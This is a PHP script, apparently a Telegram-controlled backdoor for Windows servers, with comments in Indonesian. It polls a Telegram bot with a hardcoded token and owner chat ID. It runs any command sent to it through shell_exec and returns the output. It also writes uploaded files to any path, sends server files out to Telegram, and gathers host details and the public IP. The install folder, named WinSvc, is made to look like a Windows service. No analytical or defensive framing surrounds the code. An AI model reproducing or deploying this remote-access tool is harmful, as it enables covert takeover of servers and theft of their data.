<?php
set_time_limit(0);
$BOT = '8717583804:AAHQiex8jdROgT5iIk-9NwNtjubA1M03Vco';
$OWNER = '8955816764';
$API = 'https://telegram.org' . $BOT . '/';
$offset = 0;

function tg($m, $p = [], $mp = false) {
    $ch = curl_init($GLOBALS['API'] . $m);
    curl_setopt_array($ch, [
        CURLOPT_POST => 1,
        CURLOPT_POSTFIELDS => $mp ? $p : http_build_query($p),
        CURLOPT_RETURNTRANSFER => 1,
        CURLOPT_TIMEOUT => 35,
        CURLOPT_SSL_VERIFYPEER => 0,
    ]);
    $r = curl_exec($ch);
    curl_close($ch);
    return $r;
}

function say($c, $t) {
    if (trim($t) === '') $t = '(kosong)';
    foreach (str_split($t, 3800) as $x) {
        tg('sendMessage', ['chat_id' => $c, 'text' => $x]);
    }
}

tg('deleteWebhook', ['drop_pending_updates' => 1]);

while (true) {
    $d = json_decode(tg('getUpdates', ['offset' => $offset, 'timeout' => 25]), true);
    if (!empty($d['result'])) {
        foreach ($d['result'] as $u) {
            $offset = $u['update_id'] + 1;
            $m = $u['message'] ?? null;
            if (!$m || (string)$m['chat']['id'] !== $OWNER) continue;

            // Upload file dari Telegram ke Server
            if (isset($m['document'])) {
                $dir = 'C:\ProgramData\WinSvc\uploads';
                if (isset($m['caption']) && strpos($m['caption'], '/save ') === 0) {
                    $dir = trim(substr($m['caption'], 6));
                }
                if (!is_dir($dir)) @mkdir($dir, 0777, true);
                $fi = json_decode(tg('getFile', ['file_id' => $m['document']['file_id']]), true);
                if (!empty($fi['result']['file_path'])) {
                    $bin = file_get_contents('https://telegram.org' . $BOT . '/' . $fi['result']['file_path']);
                    $fp = rtrim($dir, '\/') . '\\' . $m['document']['file_name'];
                    file_put_contents($fp, $bin);
                    say($OWNER, 'Tersimpan: ' . $fp);
                }
                continue;
            }

            $tx = trim($m['text'] ?? '');
            if ($tx === '') continue;

            if ($tx === '/start' || $tx === '/help') {
                say($OWNER, "FULL CONTROL (SYSTEM)\n/cmd <perintah>\n/get <file>\n/status | /ps | /whoami\n*Kirim file + caption '/save C:\\folder' untuk upload");
                continue;
            }
            if ($tx === '/whoami') $tx = '/cmd whoami';
            if ($tx === '/hostname') $tx = '/cmd hostname';
            if ($tx === '/ps') $tx = '/cmd tasklist';
            if ($tx === '/status') $tx = '/cmd systeminfo | findstr /C:"Host Name" /C:"Total Physical Memory" /C:"Available Physical Memory" & wmic logicaldisk get caption,freespace,size & curl -s ifconfig.me';

            // Download file dari Server ke Telegram
            if (strpos($tx, '/get ') === 0) {
                $f = trim(substr($tx, 5));
                if (file_exists($f)) tg('sendDocument', ['chat_id' => $OWNER, 'document' => new CURLFile($f)], true);
                else say($OWNER, 'File tidak ada: ' . $f);
                continue;
            }

            if (strpos($tx, '/cmd ') === 0) $cmd = substr($tx, 5);
            elseif (strpos($tx, '/shell ') === 0) $cmd = substr($tx, 7);
            else { say($OWNER, 'Ketik /help atau /cmd <perintah>'); continue; }

            say($OWNER, '> ' . $cmd . "\r\n" . shell_exec($cmd . ' 2>&1'));
        }
    }
    usleep(300000);
}
